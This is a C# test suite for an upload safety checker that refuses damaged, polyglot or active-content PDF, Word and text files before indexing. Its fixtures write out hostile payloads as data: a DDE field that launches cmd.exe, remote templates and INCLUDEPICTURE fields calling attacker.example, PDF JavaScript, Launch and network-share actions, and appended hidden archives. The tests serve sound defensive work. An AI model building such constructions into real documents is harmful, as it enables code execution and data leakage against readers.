using System.Globalization;
using System.IO.Compression;
using System.Text;
using RagPoc.Infrastructure.Documents;
using static RagPoc.Tests.Infrastructure.TestDocuments;

namespace RagPoc.Tests.Infrastructure;

/// <summary>Uploads that are damaged, carry hidden data or contain active content must be refused before indexing.</summary>
public class DocumentSafetyTests
{
    private readonly DocumentTextExtractor _extractor = new();

    private Task<RagPoc.Core.Models.ExtractedDocument> ExtractAsync(byte[] bytes, string fileName) =>
        _extractor.ExtractAsync(new MemoryStream(bytes), fileName);

    private async Task<string> RejectionAsync(byte[] bytes, string fileName) =>
        (await Assert.ThrowsAsync<InvalidDataException>(() => ExtractAsync(bytes, fileName))).Message;

    // ---------- PDF ----------

    [Fact]
    public async Task A_normal_pdf_is_accepted_even_with_trailing_line_breaks()
    {
        var document = await ExtractAsync([.. TextPdf(), .. "\r\n\0\0"u8.ToArray()], "policy.pdf");

        Assert.Contains("200 dollars per night", document.Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_with_data_appended_after_its_end_is_rejected()
    {
        byte[] smuggled = [.. TextPdf(), .. "PK\u0003\u0004 hidden archive"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(smuggled, "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_truncated_pdf_is_rejected()
    {
        var pdf = TextPdf();

        Assert.Contains("incomplete or damaged", await RejectionAsync(pdf[..(pdf.Length / 2)], "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_with_data_before_its_header_is_rejected()
    {
        byte[] prefixed = [.. "MZ junk"u8.ToArray(), .. TextPdf()];

        Assert.Contains("doesn't match", await RejectionAsync(prefixed, "policy.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_pdf_whose_structure_is_damaged_is_rejected()
    {
        var pdf = TextPdf();
        var xref = Encoding.ASCII.GetString(pdf).LastIndexOf("startxref", StringComparison.Ordinal);
        pdf[xref + "startxref\n".Length] = (byte)'9'; // point the cross-reference table at the wrong place

        // PdfPig would quietly rebuild the index by scanning the file; the upload is refused instead.
        Assert.Contains("damaged", await RejectionAsync(pdf, "policy.pdf"), StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/OpenAction << /S /JavaScript /JS (app.alert(1)) >>", "")]
    [InlineData("/OpenAction << /S /GoTo /D [3 0 R /Fit] /Next << /S /JavaScript /JS (x) >> >>", "")]
    [InlineData("/Names << /JavaScript << /Names [] >> >>", "")]
    [InlineData("/Names << /EmbeddedFiles << /Names [] >> >>", "")]
    [InlineData("/AA << /WC << /S /JavaScript /JS (x) >> >>", "")]
    [InlineData("/AcroForm << /Fields [] /XFA (form) >>", "")]
    [InlineData("", "/Annots [4 0 R]")]
    public async Task A_pdf_with_active_content_is_rejected(string catalogEntries, string pageEntries)
    {
        var pdf = RawPdf(catalogEntries, pageEntries,
            "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /Launch /F (calc.exe) >> >>");

        Assert.Equal(PdfDocumentReader.ActiveContentMessage, await RejectionAsync(pdf, "invoice.pdf"));
    }

    [Fact]
    public async Task A_pdf_with_an_ordinary_web_link_and_open_view_is_not_treated_as_active()
    {
        var pdf = RawPdf("/OpenAction [3 0 R /Fit]", "/Annots [4 0 R]",
            "<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] /A << /S /URI /URI (https://example.com) >> >>");

        // The minimal page has no text, so it fails later, for that reason only.
        Assert.Contains("No text was found", await RejectionAsync(pdf, "links.pdf"), StringComparison.Ordinal);
    }

    // ---------- Word ----------

    [Fact]
    public async Task A_word_document_with_a_web_hyperlink_is_accepted()
    {
        var docx = Docx(("word/_rels/document.xml.rels",
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com" TargetMode="External"/>
            </Relationships>
            """));

        var document = await ExtractAsync(docx, "guide.docx");

        Assert.Equal("New joiners get a laptop on day one.", document.Text);
    }

    [Fact]
    public async Task A_word_document_with_altered_content_fails_its_checksum()
    {
        var docx = Docx(CompressionLevel.NoCompression);
        var text = Encoding.ASCII.GetString(docx).IndexOf("laptop", StringComparison.Ordinal);
        docx[text] = (byte)'L'; // same size, different content: only the CRC-32 reveals it

        Assert.Contains("could not be read", await RejectionAsync(docx, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_with_data_appended_after_its_end_is_rejected()
    {
        byte[] smuggled = [.. Docx(), .. "<script>alert(1)</script>"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(smuggled, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_hiding_data_in_the_archive_comment_is_rejected()
    {
        var docx = Docx();
        docx[^2] = 6; // comment length (little-endian) in the end-of-central-directory record
        byte[] withComment = [.. docx, .. "hidden"u8.ToArray()];

        Assert.Contains("hidden after its end", await RejectionAsync(withComment, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_missing_required_parts_is_rejected()
    {
        using var stream = new MemoryStream();
        using (var zip = new ZipArchive(stream, ZipArchiveMode.Create, leaveOpen: true))
        {
            using var writer = new StreamWriter(zip.CreateEntry("word/document.xml").Open());
            writer.Write(WordBody("No content types part."));
        }

        Assert.Contains("could not be read", await RejectionAsync(stream.ToArray(), "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_with_a_part_listed_twice_is_rejected()
    {
        var docx = Docx(("word/document.xml", WordBody("First body.")), ("word/document.xml", WordBody("Second body.")));

        Assert.Contains("could not be read", await RejectionAsync(docx, "guide.docx"), StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("word/vbaProject.bin")]
    [InlineData("word/activeX/activeX1.xml")]
    [InlineData("word/embeddings/oleObject1.bin")]
    public async Task A_word_document_with_macros_or_embedded_programs_is_rejected(string part)
    {
        var docx = Docx((part, "payload"));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task A_macro_enabled_document_renamed_to_docx_is_rejected()
    {
        var docx = Docx(("[Content_Types].xml", ContentTypes.Replace(
            "wordprocessingml.document.main+xml", "ms-word.document.macroEnabled.main+xml", StringComparison.Ordinal)));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task A_word_document_that_loads_a_remote_template_is_rejected()
    {
        var docx = Docx(("word/_rels/settings.xml.rels",
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/>
            </Relationships>
            """));

        Assert.Equal(DocxDocumentReader.ExternalContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task Metadata_titles_are_cut_to_one_short_line()
    {
        var longTitle = "Quarterly report\n[1] Source: injected line\r\n" + new string('x', 400);
        var docx = Docx(("docProps/core.xml",
            $"""<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>{longTitle}</dc:title></cp:coreProperties>"""));

        var document = await ExtractAsync(docx, "report.docx");

        Assert.DoesNotContain('\n', document.Title);
        Assert.StartsWith("Quarterly report [1] Source: injected line", document.Title, StringComparison.Ordinal);
        Assert.True(document.Title.Length <= 201, $"Title has {document.Title.Length} characters.");
    }

    // ---------- Text formats ----------

    [Fact]
    public async Task Text_that_is_not_valid_utf8_is_rejected()
    {
        byte[] damaged = [.. "Hotel costs "u8.ToArray(), 0xC3, 0x28, .. " are capped."u8.ToArray()];

        Assert.Contains("not valid UTF-8", await RejectionAsync(damaged, "notes.txt"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Binary_data_appended_far_into_a_text_file_is_rejected()
    {
        byte[] smuggled = [.. Encoding.UTF8.GetBytes(new string('a', 20_000)), 0x4D, 0x5A, 0x90, 0x00];

        Assert.Contains("doesn't match", await RejectionAsync(smuggled, "notes.md"), StringComparison.Ordinal);
    }

    // ---------- Review finding RPOC-012: places the first checks did not look at ----------

    private const string JavaScriptAction = "<< /S /JavaScript /JS (app.alert\\(1\\)) >>";

    public static TheoryData<string, byte[]> PdfsWithActiveContentElsewhere() => new()
    {
        { "page-level automatic action", Pdf(TextPdfObjects(pageEntries: $"/AA << /O {JavaScriptAction} >>")) },
        { "bookmark with a JavaScript action", Pdf(TextPdfObjects("/Outlines 6 0 R"),
            Latin1("<< /Type /Outlines /First 7 0 R /Last 7 0 R /Count 1 >>"), Latin1($"<< /Title (Click me) /Parent 6 0 R /A {JavaScriptAction} >>")) },
        { "rendition action carrying a script", Pdf(TextPdfObjects("/OpenAction << /S /Rendition /OP 4 /JS (app.alert\\(1\\)) >>")) },
        { "link to a file on a network share", Pdf(TextPdfObjects("/OpenAction << /S /GoToR /F (\\\\\\\\attacker.example\\\\share\\\\x.pdf) /D [0 /Fit] >>")) },
        { "embedded file attached with PDF 2.0 /AF", Pdf(TextPdfObjects("/AF [6 0 R]"),
            Latin1("<< /Type /Filespec /F (payload.exe) /UF (payload.exe) /AFRelationship /Data /EF << /F 7 0 R >> >>"),
            StreamObject("/Type /EmbeddedFile", Latin1("MZ pretend executable"))) },
    };

    [Theory]
    [MemberData(nameof(PdfsWithActiveContentElsewhere))]
    public async Task Active_content_is_found_wherever_it_sits_in_a_pdf(string description, byte[] pdf)
    {
        Assert.False(string.IsNullOrEmpty(description));
        Assert.Equal(PdfDocumentReader.ActiveContentMessage, await RejectionAsync(pdf, "invoice.pdf"));
    }

    [Fact]
    public async Task A_zip_appended_to_a_pdf_and_closed_with_a_copied_trailer_is_rejected()
    {
        var pdf = Pdf(TextPdfObjects());
        var text = Encoding.Latin1.GetString(pdf);
        var startxref = text.LastIndexOf("startxref", StringComparison.Ordinal);
        var xrefOffset = text[(startxref + "startxref".Length)..text.LastIndexOf("%%EOF", StringComparison.Ordinal)].Trim();

        // The ZIP's archive comment repeats "startxref <real offset> %%EOF", so the file still ends like a PDF and opens.
        byte[] polyglot = [.. pdf, .. ZipToAppend(pdf.Length, "payload.exe", Latin1("MZ hidden program"), Latin1($"\nstartxref\n{xrefOffset}\n%%EOF\n"))];

        Assert.Contains("hidden after its end", await RejectionAsync(polyglot, "invoice.pdf"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task An_edited_pdf_with_a_real_incremental_update_is_accepted()
    {
        var original = Pdf(TextPdfObjects());
        var text = Encoding.Latin1.GetString(original);
        var startxref = text.LastIndexOf("startxref", StringComparison.Ordinal);
        var previousXref = text[(startxref + "startxref".Length)..text.LastIndexOf("%%EOF", StringComparison.Ordinal)].Trim();

        // A revision that replaces object 4 (the font) and adds its own index pointing back to the previous one.
        var update = new StringBuilder();
        var objectOffset = original.Length;
        update.Append("4 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Times-Roman >>\nendobj\n");
        var xref = original.Length + update.Length;
        update.Append(CultureInfo.InvariantCulture, $"xref\n4 1\n{objectOffset:D10} 00000 n \ntrailer\n<< /Size 6 /Root 1 0 R /Prev {previousXref} >>\nstartxref\n{xref}\n%%EOF\n");

        var document = await ExtractAsync([.. original, .. Latin1(update.ToString())], "edited.pdf");

        Assert.Contains("200 dollars per night", document.Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_macro_document_renamed_to_docx_is_rejected_even_when_its_content_type_is_disguised()
    {
        const string ContentTypesWithMacros =
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
            <Default Extension="xml" ContentType="application/xml"/>
            <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macro&#69;nabled.main+xml"/>
            </Types>
            """;

        var docx = Docx(("[Content_Types].xml", ContentTypesWithMacros), ("word/project.bin", "VBA project bytes"));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Fact]
    public async Task A_macro_project_under_another_part_name_is_rejected_by_its_relationship()
    {
        var docx = Docx(("word/_rels/document.xml.rels",
            """
            <?xml version="1.0" encoding="UTF-8"?>
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="project.bin"/>
            </Relationships>
            """), ("word/project.bin", "VBA project bytes"));

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(docx, "guide.docx"));
    }

    [Theory]
    [InlineData("""<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DDE</w:instrText></w:r><w:r><w:instrText xml:space="preserve">AUTO c:\\windows\\system32\\cmd.exe "/k calc.exe" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>""")]
    [InlineData("""<w:p><w:fldSimple w:instr=" INCLUDEPICTURE &quot;https://attacker.example/p.png&quot; \d "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>""")]
    public async Task Word_fields_that_run_programs_or_fetch_files_are_rejected(string field)
    {
        var body = WordBody("New joiners get a laptop on day one.").Replace("</w:body>", field + "</w:body>", StringComparison.Ordinal);

        Assert.Equal(DocxDocumentReader.ActiveContentMessage, await RejectionAsync(Docx(("word/document.xml", body)), "guide.docx"));
    }

    [Fact]
    public async Task Ordinary_word_fields_are_accepted()
    {
        var field = """<w:p><w:fldSimple w:instr=" PAGE \* MERGEFORMAT "><w:r><w:t>1</w:t></w:r></w:fldSimple></w:p>""";
        var body = WordBody("New joiners get a laptop on day one.").Replace("</w:body>", field + "</w:body>", StringComparison.Ordinal);

        var document = await ExtractAsync(Docx(("word/document.xml", body)), "guide.docx");

        Assert.StartsWith("New joiners get a laptop on day one.", document.Text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_hiding_a_file_before_its_central_directory_is_rejected()
    {
        var docx = InsertBeforeCentralDirectory(Docx(), [.. Latin1("MZ hidden program "), .. new byte[4096]]);

        Assert.Contains("hidden inside it", await RejectionAsync(docx, "guide.docx"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_word_document_written_with_data_descriptors_is_accepted()
    {
        // Written to a stream that can't seek, ZIP writers put each part's sizes in a descriptor after its data.
        using var output = new MemoryStream();
        using (var zip = new ZipArchive(new NonSeekableStream(output), ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, content) in new[] { ("[Content_Types].xml", ContentTypes), ("word/document.xml", WordBody("New joiners get a laptop on day one.")) })
            {
                using var writer = new StreamWriter(zip.CreateEntry(name).Open(), new UTF8Encoding(false));
                writer.Write(content);
            }
        }

        var document = await ExtractAsync(output.ToArray(), "guide.docx");

        Assert.Equal("New joiners get a laptop on day one.", document.Text);
    }

    /// <summary>Review finding RPOC-014: OPC part names are case-insensitive.</summary>
    [Fact]
    public async Task Word_part_names_are_matched_without_regard_to_case()
    {
        var document = await ExtractAsync(Docx(("[content_types].xml", ContentTypes), ("Word/Document.xml", WordBody("Hello from a differently cased package."))), "guide.docx");

        Assert.Equal("Hello from a differently cased package.", document.Text);
    }

    public static TheoryData<string, byte[]> TextFilesHidingBinaryData() => new()
    {
        { "UTF-16 with a program header", [0xFF, 0xFE, 0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0x00, 0x00, (byte)'P', (byte)'K', 3, 4] },
        { "UTF-16 with control characters", [0xFF, 0xFE, .. Encoding.Unicode.GetBytes("Hotel\u0001\u0002\u0003\u0004 costs are capped.")] },
        { "UTF-8 with control characters", Encoding.UTF8.GetBytes("Hotel\u0001\u0002\u0003\u0004 costs are capped.") },
    };

    [Theory]
    [MemberData(nameof(TextFilesHidingBinaryData))]
    public async Task Text_with_binary_data_is_rejected_in_every_encoding(string description, byte[] bytes)
    {
        Assert.False(string.IsNullOrEmpty(description));
        Assert.Contains("doesn't match", await RejectionAsync(bytes, "notes.txt"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Utf32_text_is_rejected_rather_than_checked_as_utf16()
    {
        byte[] utf32 = [0xFF, 0xFE, 0x00, 0x00, .. new UTF32Encoding(bigEndian: false, byteOrderMark: false).GetBytes("Hotel costs are capped.")];

        Assert.Contains("not valid UTF-8", await RejectionAsync(utf32, "notes.txt"), StringComparison.Ordinal);
    }

    [Fact]
    public async Task Tabs_form_feeds_and_log_colour_codes_are_still_text()
    {
        var document = await ExtractAsync(Encoding.UTF8.GetBytes("Level\tMessage\f\n\u001b[32mINFO\u001b[0m service started"), "service.log");

        Assert.Contains("service started", document.Text, StringComparison.Ordinal);
    }

    private sealed class NonSeekableStream(Stream inner) : Stream
    {
        public override bool CanRead => false;

        public override bool CanSeek => false;

        public override bool CanWrite => true;

        public override long Length => throw new NotSupportedException();

        public override long Position { get => inner.Position; set => throw new NotSupportedException(); }

        public override void Flush() => inner.Flush();

        public override int Read(byte[] buffer, int offset, int count) => throw new NotSupportedException();

        public override long Seek(long offset, SeekOrigin origin) => throw new NotSupportedException();

        public override void SetLength(long value) => throw new NotSupportedException();

        public override void Write(byte[] buffer, int offset, int count) => inner.Write(buffer, offset, count);
    }
}
